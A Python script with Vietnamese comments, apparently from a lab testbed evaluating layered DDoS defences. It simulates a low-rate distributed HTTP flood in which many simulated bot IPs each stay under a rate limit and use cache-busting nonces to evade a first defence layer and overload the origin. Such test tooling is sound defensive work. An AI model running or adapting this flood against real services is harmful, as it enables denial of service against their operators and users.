"""
Kịch bản 2 (3.2.2): Tấn công tầng ứng dụng phân tán tốc độ thấp (Low-Rate Distributed Flood).
Đặc trưng kỹ thuật để vượt qua Phòng ngự 1 (L1):
  - Giả lập mạng Botnet gồm nhiều nguồn IP độc lập (mặc định 45 IP: 10.20.0.1 .. 10.20.0.45).
  - Mỗi IP chỉ bắn ~3.0 req/s (THẤP HƠN ngưỡng Rate Limit 8 req/s -> không bao giờ dính 429).
  - Mỗi yêu cầu gắn thêm chuỗi nhiễu ngẫu nhiên (cache-busting: &r=<nonce>) để vô hiệu hóa TTL Cache.
  - Tổng lưu lượng cộng dồn (~135 req/s) đi thẳng qua L1, làm bão hòa Concurrency Limit (503) và
    làm nghẽn Origin. Chỉ bị triệt tiêu khi bật Phòng ngự 2 (L2 Baseline Anomaly & Dynamic Filter).
"""
import argparse
import asyncio
import random
import time
from collections import Counter

import httpx

KEYWORDS = ["Laptop", "Samsung", "Router", "SSD", "Gaming", "Apple", "Cisco", "RAM", "Dell", "Sony"]


async def run_attack_s2(
    target_url: str,
    duration: int,
    num_bots: int = 45,
    rps_per_bot: float = 3.0,
) -> dict:
    status_counts: Counter = Counter()
    end_time = time.monotonic() + duration
    interval = 1.0 / max(0.5, rps_per_bot)
    bot_ips = [f"10.20.0.{i}" for i in range(1, num_bots + 1)]

    async with httpx.AsyncClient(
        limits=httpx.Limits(max_connections=num_bots * 4 + 40, max_keepalive_connections=num_bots * 2),
        timeout=httpx.Timeout(5.0),
    ) as client:

        async def bot_loop(bot_ip: str, seed_offset: int):
            rng = random.Random(1000 + seed_offset)
            # Rải đều thời điểm khởi phát giữa các bot giống mạng phân tán thật
            await asyncio.sleep(rng.uniform(0.0, min(0.5, interval)))
            seq = 0
            while time.monotonic() < end_time:
                seq += 1
                kw = rng.choice(KEYWORDS)
                nonce = f"{seed_offset}_{seq}_{rng.randint(1000, 9999)}"
                url = f"{target_url.rstrip('/')}/api/search?q={kw}&sort=relevance&r={nonce}"
                t_req = time.monotonic()
                try:
                    resp = await client.get(url, headers={"X-Simulated-IP": bot_ip})
                    status_counts[str(resp.status_code)] += 1
                except httpx.TimeoutException:
                    status_counts["timeout"] += 1
                except httpx.RequestError:
                    status_counts["error"] += 1
                elapsed = time.monotonic() - t_req
                sleep_left = interval - elapsed
                if sleep_left > 0 and time.monotonic() < end_time:
                    await asyncio.sleep(sleep_left)

        tasks = [asyncio.create_task(bot_loop(ip, idx)) for idx, ip in enumerate(bot_ips, start=1)]
        await asyncio.gather(*tasks, return_exceptions=True)

    total = sum(status_counts.values())
    return {
        "scenario": "S2_LowRate_Distributed",
        "duration_sec": duration,
        "num_bots": num_bots,
        "rps_per_bot": rps_per_bot,
        "total_sent": total,
        "attack_rps": round(total / max(1, duration), 2),
        "status_counts": dict(status_counts),
    }


def main():
    parser = argparse.ArgumentParser(description="Kich ban 2 - Low-Rate Distributed Flood")
    parser.add_argument("--target", default="http://127.0.0.1:8080")
    parser.add_argument("--duration", type=int, default=22)
    parser.add_argument("--bots", type=int, default=45, help="So nguon IP bot gia lap")
    parser.add_argument("--rps-per-bot", type=float, default=3.0, help="Toc do moi bot (duoi nguong Rate Limit 8 req/s)")
    args = parser.parse_args()

    print(
        f"[ATTACK S2] Low-Rate Distributed -> {args.target}/api/search | "
        f"Bots={args.bots} x {args.rps_per_bot} req/s | T={args.duration}s"
    )
    res = asyncio.run(run_attack_s2(args.target, args.duration, args.bots, args.rps_per_bot))
    print(f"[ATTACK S2] Hoan tat: Tong={res['total_sent']} req | {res['attack_rps']} req/s | Status={res['status_counts']}")


if __name__ == "__main__":
    main()
